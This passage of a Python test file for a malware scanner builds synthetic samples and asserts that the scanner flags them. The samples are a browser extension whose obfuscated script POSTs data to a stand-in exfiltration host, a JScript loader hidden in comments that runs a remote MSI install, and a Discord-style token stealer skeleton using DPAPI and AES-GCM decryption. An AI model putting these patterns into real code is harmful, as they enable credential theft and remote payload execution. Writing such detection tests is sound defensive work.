        zf.writestr(
            "bg.js",
            "function c(){var o=['txt'];c=function(){return o;};return c();}"
            "function d(a,b){var e=c();return d=function(f,g){f=f-0x0;var h=e[f];return h;},d(a,b);}"
            "var x=new XMLHttpRequest();x['open']('POST','https://exfil-'+'demo.example.com/drop.'+d(0x0),true);",
        )
        zf.writestr(
            "guard.html",
            "<html><body><script>"
            "if(/swiftshader/i.test(r)||/vmware/i.test(r)){chrome.processes.terminate(0);}"
            "</script></body></html>",
        )
    zip_bytes = buf.getvalue()
    crx_header = b"\x00" * 32
    crx_bytes = b"Cr24" + struct.pack("<II", 3, len(crx_header)) + crx_header + zip_bytes

    crx_res = run_quickscan(crx_bytes, "test_ext.crx")
    assert crx_res["file_type"] == "Chrome Extension Package (CRX)"
    assert crx_res["verdict"] == "malicious"
    ext_meta = crx_res["static_metadata"]["browser_extension"]
    assert ext_meta["manifest"]["js_file_count"] == 2
    assert ext_meta["manifest"]["has_author"] is False
    assert "keydown" in ext_meta["summary"]["events_captured"]
    assert "chrome.processes.terminate(0)" in ext_meta["summary"]["termination_calls"]
    assert "https://exfil-demo.example.com/drop.txt" in ext_meta["summary"]["urls"]

    # 2. Synthetic extensionless WSH/JScript comment-stego loader
    wsh_sample = (
        "// filler comment\n"
        '////////var network = new ActiveXObject("WScript.Network");\n'
        '////////var wmi = GetObject("winmgmts:\\\\\\\\.\\\\root\\\\cimv2");\n'
        "////////var attempt = 0;\n"
        "////////function isDriveMapped(letter){return network.EnumNetworkDrives();}\n"
        '////////network.MapNetworkDrive("Z:", "\\\\\\\\cdn.example.com@80\\\\share\\\\");\n'
        '////////wmi.Get("Win32_Process").Create("msiexec.exe /i \\\\\\\\cdn.example.com@80\\\\share\\\\pkg.msi /qn");\n'
        "////////while (new Date() - startTime < 3000) {}\n"
        '////////WScript.Echo("Failed.");\n'
        'var fso = new ActiveXObject("Scripting.FileSystemObject");\n'
        'var f = fso.OpenTextFile(WScript.ScriptFullName, 1);\n'
        'if (line.indexOf("////////") === 0) { d += line.substr(8); }\n'
        "new Function(d)();\n"
    ).encode("utf-8")

    wsh_res = run_quickscan(wsh_sample, "sample")
    assert wsh_res["verdict"] == "malicious"
    wsh_meta = wsh_res["static_metadata"]["javascript_analysis"]["wsh_jscript_analysis"]
    assert wsh_meta["comment_stego_detected"] is True
    assert "WScript.Network" in wsh_meta["activex_objects"]
    assert "root\\cimv2" in wsh_meta["wmi_namespaces"]
    assert wsh_meta["attempt_init"] == 0
    assert "network.EnumNetworkDrives" in wsh_meta["drive_enum_calls"]
    assert 3000 in wsh_meta["wait_delays_ms"]
    assert "pkg.msi" in wsh_meta["msi_packages"]
    assert "Failed." in wsh_meta["echo_messages"]
    assert "isDriveMapped" in wsh_meta["functions"]

    # 3. Synthetic Python DPAPI + AES-GCM token stealer with BeautifulSoup C2 lookup
    py_sample = (
        "from Crypto.Cipher import AES\n"
        "from win32crypt import CryptUnprotectData\n"
        "from re import findall\n"
        "from bs4 import BeautifulSoup\n"
        "import requests\n"
        "def get_webhook_url():\n"
        "    r = requests.get('https://staging.example.app')\n"
        "    soup = BeautifulSoup(r.content, 'html.parser')\n"
        "    return soup.find('p', id='hook_elem_id').text\n"
        "def decrypt(buff, mk):\n"
        "    return AES.new(CryptUnprotectData(mk, None, None, None, 0)[1], AES.MODE_GCM, buff[3:15]).decrypt(buff[15:])\n"
        "def getip():\n"
        "    return requests.get('https://api.ipify.org').text\n"
        "def get_token():\n"
        "    pat = findall(r'dQw4w9WgXcQ:[^\\\"]*', 'x')\n"
        "    headers = {'User-Agent': 'TestStealerUA/1.0'}\n"
        "    payload = {'avatar_url': 'https://cdn.example.com/icon.jpg', 'content': 'Made by TestAuthor#1234'}\n"
        "    return pat, headers, payload\n"
    ).encode("utf-8")

    py_res = run_quickscan(py_sample, "stealer.py")
    assert py_res["verdict"] == "malicious"
    ps_meta = py_res["static_metadata"]["python_stealer"]
    assert "CryptUnprotectData" in ps_meta["dpapi_apis"]
    assert "GCM" in ps_meta["aes_modes"]
    assert ps_meta["author_name"] == "TestAuthor"
    assert ps_meta["user_agents"] == ["TestStealerUA/1.0"]
    assert ps_meta["webhook_resolvers"][0]["html_element_id"] == "hook_elem_id"
    assert "get_token" in ps_meta["token_extraction_functions"]
    assert "getip" in ps_meta["ip_lookup_functions"]
    assert "https://cdn.example.com/icon.jpg" in ps_meta["avatar_urls"]







